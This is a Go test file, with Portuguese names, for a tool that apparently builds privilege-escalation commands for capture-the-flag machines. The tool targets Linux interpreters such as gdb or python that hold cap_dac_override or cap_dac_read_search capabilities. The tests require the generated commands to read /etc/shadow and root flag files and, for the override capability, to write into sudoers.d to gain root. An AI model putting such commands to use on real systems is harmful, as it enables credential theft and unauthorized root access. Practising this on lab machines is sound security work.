package main

import (
	"strings"
	"testing"
)

func TestComandoDeLeituraDoGDBEhOQueFunciona(t *testing.T) {
	cmds := cmdsDACParaRelatorio("/usr/bin/gdb", "cap_dac_override=ep")
	if len(cmds) == 0 {
		t.Fatal("gdb com cap_dac_override tem de vir com comando")
	}
	junto := strings.Join(cmds, "\n")
	for _, quer := range []string{"gdb", "-nx", "set pagination off", "python", "os.listdir('/root')", "/etc/shadow"} {
		if !strings.Contains(junto, quer) {
			t.Errorf("faltou %q nos comandos:\n%s", quer, junto)
		}
	}
	if strings.Contains(junto, "setuid") {
		t.Errorf("cap_dac_* não chama setuid — o kernel recusa:\n%s", junto)
	}
	if !strings.Contains(junto, "sudoers.d") {
		t.Errorf("cap_dac_override também escreve: o caminho para root precisa aparecer:\n%s", junto)
	}
}

func TestReadSearchNaoPropoeEscrita(t *testing.T) {
	cmds := strings.Join(cmdsDACParaRelatorio("/usr/bin/python3.11", "cap_dac_read_search=ep"), "\n")
	if cmds == "" {
		t.Fatal("python com cap_dac_read_search tem de vir com comando de leitura")
	}
	if strings.Contains(cmds, "sudoers.d") || strings.Contains(cmds, "'w'") {
		t.Errorf("read_search não escreve:\n%s", cmds)
	}
	if !strings.Contains(cmds, "open('/root/root.txt')") {
		t.Errorf("a leitura da flag é o ponto:\n%s", cmds)
	}
}

func TestCapsDACClassifica(t *testing.T) {
	casos := []struct {
		caps         string
		dac, escreve bool
	}{
		{"cap_dac_override=ep", true, true},
		{"cap_dac_read_search=ep", true, false},
		{"cap_setuid=ep", false, false},
		{"cap_net_raw=ep", false, false},
		{"cap_chown,cap_dac_override,cap_setuid=p", true, true},
	}
	for _, c := range casos {
		d, e := capsDAC(c.caps)
		if d != c.dac || e != c.escreve {
			t.Errorf("%q → dac=%v escreve=%v; queria %v/%v", c.caps, d, e, c.dac, c.escreve)
		}
	}
}

func TestBinarioNaoInterpretavelNaoRecebeComando(t *testing.T) {
	if c := cmdsDACParaRelatorio("/usr/bin/mtr-packet", "cap_dac_override=ep"); c != nil {
		t.Errorf("mtr-packet não interpreta código: %v", c)
	}
	if _, _, ok := dacDoCaminho("/usr/bin/ping"); ok {
		t.Error("ping não está no catálogo de interpretadores")
	}
}

func TestPythonVersionadoCasa(t *testing.T) {
	nome, _, ok := dacDoCaminho("/usr/bin/python3.11")
	if !ok || nome != "python" {
		t.Errorf("python3.11 devia casar com python, veio %q ok=%v", nome, ok)
	}
}

func TestAnaliseDizQueNaoEhRoot(t *testing.T) {
	detalhe := ""
	if temDAC, escreve := capsDAC("cap_dac_override=ep"); temDAC && escreve {
		if _, _, interp := dacDoCaminho("/usr/bin/gdb"); interp {
			detalhe = "o uid NÃO muda: isto sozinho não é shell root"
		}
	}
	if detalhe == "" {
		t.Fatal("a análise não reconheceu gdb + cap_dac_override")
	}
	if !strings.Contains(detalhe, "não é shell root") {
		t.Error("o achado tem de negar o root explicitamente")
	}
}

func TestCandidatosDeFlagVemDaListagemReal(t *testing.T) {
	nomes := nomesDaListagem("['.cache', '.npm', '.profile', '.ssh', '.bash_history', 'snap', '.env', 'r0Ot.txt', 'supabase', '.local', '.bashrc']")
	if !contemStr(nomes, "r0Ot.txt") || contemStr(nomes, "..") {
		t.Fatalf("listagem do Python lida errado: %v", nomes)
	}
	cands := candidatosDeFlag(nomes)
	if !contemStr(cands, "r0Ot.txt") {
		t.Errorf("o arquivo real da listagem tem de entrar: %v", cands)
	}
	for _, canonico := range []string{"root.txt", "flag.txt"} {
		if !contemStr(cands, canonico) {
			t.Errorf("os nomes canônicos entram mesmo sem estar na listagem: %v", cands)
		}
	}
	for _, fora := range []string{".bashrc", ".ssh", "snap"} {
		if contemStr(cands, fora) {
			t.Errorf("%s não é candidato a flag: %v", fora, cands)
		}
	}
	if len(cands) > 6 {
		t.Errorf("o orçamento de leituras é 6, veio %d: %v", len(cands), cands)
	}
}

func TestListagemDeOutrosInterpretadores(t *testing.T) {
	if n := nomesDaListagem("r0Ot.txt\n.bashrc\nsnap\n"); !contemStr(n, "r0Ot.txt") || len(n) != 3 {
		t.Errorf("saída por linha lida errado: %v", n)
	}
	php := "Array\n(\n    [0] => .\n    [1] => ..\n    [2] => root.txt\n)\n"
	n := nomesDaListagem(php)
	if !contemStr(n, "root.txt") || contemStr(n, "0") || contemStr(n, "Array") {
		t.Errorf("print_r lido errado: %v", n)
	}
}

func TestFlagDeRootEhReconhecidaNoConteudo(t *testing.T) {
	if f := reFlagRoot.FindString("flag{a1b2-c3d4-e5f6}\n"); f != "flag{a1b2-c3d4-e5f6}" {
		t.Errorf("flag não reconhecida: %q", f)
	}
	if f := reFlagRoot.FindString("root:x:0:0:root:/root:/bin/bash"); f != "" {
		t.Errorf("linha do passwd não é flag: %q", f)
	}
}

func TestLinhaDeComandoEhReexecutavel(t *testing.T) {
	_, tec, _ := dacDoCaminho("/usr/bin/gdb")
	linha := linhaDeComando("/usr/bin/gdb", tec.ler("/root/r0Ot.txt"))
	for _, quer := range []string{`-ex "set pagination off"`, `open('/root/r0Ot.txt')`, "-ex quit"} {
		if !strings.Contains(linha, quer) {
			t.Errorf("faltou %q em: %s", quer, linha)
		}
	}
}
